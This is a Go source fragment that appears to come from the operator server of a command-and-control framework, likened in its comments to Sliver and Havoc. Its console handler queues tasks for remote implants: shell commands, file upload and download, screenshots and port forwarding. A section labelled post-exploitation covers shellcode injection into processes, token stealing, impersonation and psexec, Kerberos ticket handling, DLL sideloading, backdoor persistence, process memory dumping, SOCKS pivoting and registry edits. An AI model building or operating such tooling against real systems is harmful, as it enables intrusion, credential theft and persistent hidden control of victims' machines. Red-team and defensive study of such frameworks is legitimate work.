    else { try{var h=JSON.parse(ev.data);if(h.type==='exit')write('\n[process exited]');}catch(_){} }
  };
  w.addEventListener('unload',function(){try{ws.close();}catch(_){}});
}
</script>`))

func init() {
	// Associate the row template with the page so {{template "rows" .Rows}} works.
	template.Must(pageTmpl.New("rows").Parse(rowsSrc))
}

// handleAction is the console form endpoint: enqueue a task for an agent.
func (s *server) handleAction(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST only")
		return
	}
	agentID := r.FormValue("agent_id")
	kind := r.FormValue("kind")
	if agentID == "" || kind == "" {
		writeErr(w, http.StatusBadRequest, "agent_id and kind required")
		return
	}
	if _, _, ok := s.st.Agent(r.Context(), agentID); !ok {
		writeErr(w, http.StatusNotFound, "unknown agent")
		return
	}
	var payload []byte
	switch kind {
	case "exec":
		cmd := r.FormValue("cmd")
		if cmd == "" {
			writeErr(w, http.StatusBadRequest, "cmd required")
			return
		}
		m := map[string]any{"cmd": cmd}
		if r.FormValue("background") == "1" {
			m["background"] = true
		}
		payload, _ = json.Marshal(m)
	case "service":
		name := r.FormValue("name")
		if name == "" {
			writeErr(w, http.StatusBadRequest, "name required")
			return
		}
		payload, _ = json.Marshal(map[string]any{"name": name, "action": r.FormValue("action")})
	case "file_get":
		path := r.FormValue("path")
		if path == "" {
			writeErr(w, http.StatusBadRequest, "path required")
			return
		}
		payload, _ = json.Marshal(map[string]any{"path": path})
	case "file_put":
		path := r.FormValue("path")
		if path == "" {
			writeErr(w, http.StatusBadRequest, "path required")
			return
		}
		content := r.FormValue("content")
		payload, _ = json.Marshal(map[string]any{
			"path": path,
			"content_b64": base64.StdEncoding.EncodeToString([]byte(content)),
		})
	case "ls":
		path := r.FormValue("path")
		if path == "" {
			path = "."
		}
		payload, _ = json.Marshal(map[string]any{"path": path})
	case "proc_list":
		payload, _ = json.Marshal(map[string]any{"filter": r.FormValue("filter")})
	case "proc_kill":
		pid, _ := strconv.Atoi(r.FormValue("pid"))
		if pid <= 1 {
			writeErr(w, http.StatusBadRequest, "pid required (>1)")
			return
		}
		payload, _ = json.Marshal(map[string]any{"pid": pid, "force": r.FormValue("force") == "1"})
	case "screenshot":
		payload, _ = json.Marshal(map[string]any{"quality": 60, "max_width": 1024})
	case "job":
		action := r.FormValue("job_action")
		if action == "" {
			action = "list"
		}
		payload, _ = json.Marshal(map[string]any{"action": action, "id": r.FormValue("job_id")})
	case "rportfwd":
		payload, _ = json.Marshal(map[string]any{
			"action": r.FormValue("rf_action"),
			"listen": r.FormValue("listen"),
			"target": r.FormValue("target"),
		})
	case "whoami", "getuid", "getgid", "getpid", "ping", "mount", "pwd", "ifconfig", "netstat":
		payload = []byte(`{}`)
	case "env":
		payload, _ = json.Marshal(map[string]any{"filter": r.FormValue("filter")})
	case "cat":
		payload, _ = json.Marshal(map[string]any{"path": r.FormValue("path")})
	case "cd":
		payload, _ = json.Marshal(map[string]any{"path": r.FormValue("path")})
	case "head", "tail":
		n, _ := strconv.Atoi(r.FormValue("n"))
		payload, _ = json.Marshal(map[string]any{
			"path": r.FormValue("path"), "n": n, "lines": r.FormValue("lines") == "1",
		})
	case "mkdir":
		payload, _ = json.Marshal(map[string]any{"path": r.FormValue("path")})
	case "rm":
		payload, _ = json.Marshal(map[string]any{
			"path": r.FormValue("path"), "recursive": r.FormValue("recursive") == "1",
		})
	case "cp", "mv":
		payload, _ = json.Marshal(map[string]any{"src": r.FormValue("src"), "dst": r.FormValue("dst")})
	case "chmod":
		payload, _ = json.Marshal(map[string]any{"path": r.FormValue("path"), "mode": r.FormValue("mode")})
	case "grep":
		payload, _ = json.Marshal(map[string]any{"path": r.FormValue("path"), "pattern": r.FormValue("pattern")})
	case "reboot":
		payload = []byte(`{}`)

	// --- Exploitation / post-exploitation primitives (see agent xpl.go). ---
	case "inject":
		pid, _ := strconv.Atoi(r.FormValue("pid"))
		if pid <= 0 {
			writeErr(w, http.StatusBadRequest, "pid required")
			return
		}
		payload, _ = json.Marshal(map[string]any{
			"pid": pid,
			"shellcode_b64": r.FormValue("shellcode_b64"),
			"shellcode_path": r.FormValue("shellcode_path"),
		})
	case "shellcode":
		payload, _ = json.Marshal(map[string]any{
			"content_b64": r.FormValue("content_b64"),
			"path":        r.FormValue("path"),
			"args":        strings.Fields(r.FormValue("args")),
			"wait":        r.FormValue("wait") == "1",
		})
	case "impersonate", "psexec":
		cmd := r.FormValue("cmd")
		if cmd == "" {
			writeErr(w, http.StatusBadRequest, "cmd required")
			return
		}
		pid, _ := strconv.Atoi(r.FormValue("pid"))
		payload, _ = json.Marshal(map[string]any{
			"user": r.FormValue("user"),
			"pid":  pid,
			"cmd":  cmd,
			"args": strings.Fields(r.FormValue("args")),
		})
	case "kerberos":
		payload, _ = json.Marshal(map[string]any{
			"action": r.FormValue("action"),
			"file":   r.FormValue("file"),
		})
	case "execute_assembly":
		payload, _ = json.Marshal(map[string]any{
			"path": r.FormValue("path"),
			"args": strings.Fields(r.FormValue("args")),
		})
	case "backdoor":
		payload, _ = json.Marshal(map[string]any{
			"action": r.FormValue("action"),
			"name":   r.FormValue("name"),
			"exe":    r.FormValue("exe"),
		})
	case "sideload":
		dir := r.FormValue("dir")
		lib := r.FormValue("lib_name")
		if dir == "" || lib == "" {
			writeErr(w, http.StatusBadRequest, "dir and lib_name required")
			return
		}
		payload, _ = json.Marshal(map[string]any{
			"dir": dir,
			"lib_name": lib,
			"content_b64": r.FormValue("content_b64"),
			"source_path": r.FormValue("source_path"),
			"target": r.FormValue("target"),
			"target_args": strings.Fields(r.FormValue("target_args")),
			"preload": r.FormValue("preload") == "1",
		})
	case "wg_portfwd":
		payload, _ = json.Marshal(map[string]any{
			"action": r.FormValue("action"),
			"iface":  r.FormValue("iface"),
			"config_b64": r.FormValue("config_b64"),
			"config_path": r.FormValue("config_path"),
		})
	case "pivot":
		action := r.FormValue("action")
		if action == "" {
			action = "start"
		}
		switch action {
		case "start", "socks5", "stop", "list":
		default:
			writeErr(w, http.StatusBadRequest,
				"action must be start|socks5|stop|list")
			return
		}
		if action == "start" && r.FormValue("target") == "" {
			writeErr(w, http.StatusBadRequest,
				"target required for start (use action=socks5 for a proxy)")
			return
		}
		if action == "stop" && r.FormValue("listen") == "" {
			writeErr(w, http.StatusBadRequest, "listen required for stop")
			return
		}
		payload, _ = json.Marshal(map[string]any{
			"action": action,
			"listen": r.FormValue("listen"),
			"target": r.FormValue("target"),
		})
	case "procdump":
		pid, _ := strconv.Atoi(r.FormValue("pid"))
		if pid <= 0 {
			writeErr(w, http.StatusBadRequest, "pid required")
			return
		}
		maxMB, _ := strconv.Atoi(r.FormValue("max_mb"))
		payload, _ = json.Marshal(map[string]any{
			"pid": pid, "path": r.FormValue("path"), "max_mb": maxMB,
		})
	case "registry":
		key := r.FormValue("key")
		if key == "" {
			writeErr(w, http.StatusBadRequest, "key required")
			return
		}
		payload, _ = json.Marshal(map[string]any{
			"action": r.FormValue("action"),
			"root":   r.FormValue("root"),
			"key":    key,
			"name":   r.FormValue("name"),
			"value":  r.FormValue("value"),
			"type":   r.FormValue("type"),
		})
	case "migrate":
		payload, _ = json.Marshal(map[string]any{
			"state_path": r.FormValue("state_path"),
			"server":     r.FormValue("server"),
		})
	case "memfile":
		action := r.FormValue("action")
		if action == "" {
			action = "list"
		}
		payload, _ = json.Marshal(map[string]any{
			"action": action,
			"name":   r.FormValue("name"),
			"content_b64": r.FormValue("content_b64"),
			"path":   r.FormValue("path"),
		})
	case "token_steal":
		pid, _ := strconv.Atoi(r.FormValue("pid"))
		if pid <= 0 {
			writeErr(w, http.StatusBadRequest, "pid required")
			return
		}
		payload, _ = json.Marshal(map[string]any{"pid": pid})

	case "desktop_start":
		s.handleDesktopStart(w, r)
		return
	default:
		writeErr(w, http.StatusBadRequest, "unknown kind "+kind)
		return
	}
	id := newID()
	if err := s.st.EnqueueTask(r.Context(), store.Task{
		ID: id, AgentID: agentID, Kind: kind, Payload: payload, Created: time.Now(),
	}); err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return
	}
	s.wake(agentID)
	if s.notifier != nil {
		_ = s.notifier.NotifyTask(r.Context(), agentID)
	}
	writeJSON(w, http.StatusOK, map[string]any{"task_id": id, "kind": kind})
}

// handleTaskHistory serves GET /admin/api/v1/tasks?agent_id=..&limit=N — the
// per-agent task log the console's "history" button renders (Sliver's `tasks`,
// Havoc's command log). Newest first, with results inlined.
func (s *server) handleTaskHistory(w http.ResponseWriter, r *http.Request) {
	agentID := r.URL.Query().Get("agent_id")
	if agentID == "" {
		writeErr(w, http.StatusBadRequest, "agent_id required")
		return
	}
	limit := 40
	if v := r.URL.Query().Get("limit"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 500 {
			limit = n
		}
	}
	tasks, err := s.st.ListTasks(r.Context(), agentID, limit)
	if err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return
	}
	type row struct {
		ID        string `json:"id"`
		Kind      string `json:"kind"`
		Created   string `json:"created"`
		Done      bool   `json:"done"`
		HasResult bool   `json:"has_result"`
		ExitCode  int    `json:"exit_code"`
	}
	out := make([]row, 0, len(tasks))
	for _, t := range tasks {
		out = append(out, row{
			ID: t.ID, Kind: t.Kind, Created: t.Created.Format("2006-01-02 15:04:05"),
			Done: t.Done, HasResult: t.HasResult, ExitCode: t.Result.ExitCode,
		})
	}
	writeJSON(w, http.StatusOK, map[string]any{"agent_id": agentID, "tasks": out})
}

// handleAgentMeta: POST /admin/api/v1/agents/meta {agent_id, alias, tags}
// Sets the operator-owned display name and tags (Sliver session rename).
func (s *server) handleAgentMeta(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST only")
		return
	}
	var req struct {
		AgentID string   `json:"agent_id"`
		Alias   string   `json:"alias"`
		Tags    []string `json:"tags"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil || req.AgentID == "" {
		writeErr(w, http.StatusBadRequest, "agent_id required")
		return
	}
	if err := s.st.SetAgentMeta(r.Context(), req.AgentID, req.Alias, req.Tags); err != nil {
		writeErr(w, http.StatusNotFound, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"status": "ok"})
}

// handleStatic serves the vendored HTMX file.
func (s *server) handleStatic(w http.ResponseWriter, r *http.Request) {
	name := strings.TrimPrefix(r.URL.Path, "/admin/static/")
	switch name {
	case "htmx.min.js":
		data, err := assetsFS.ReadFile("static/" + name)
		if err != nil {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Type", "application/javascript")
		_, _ = w.Write(data)
	default:
		http.NotFound(w, r)
	}
}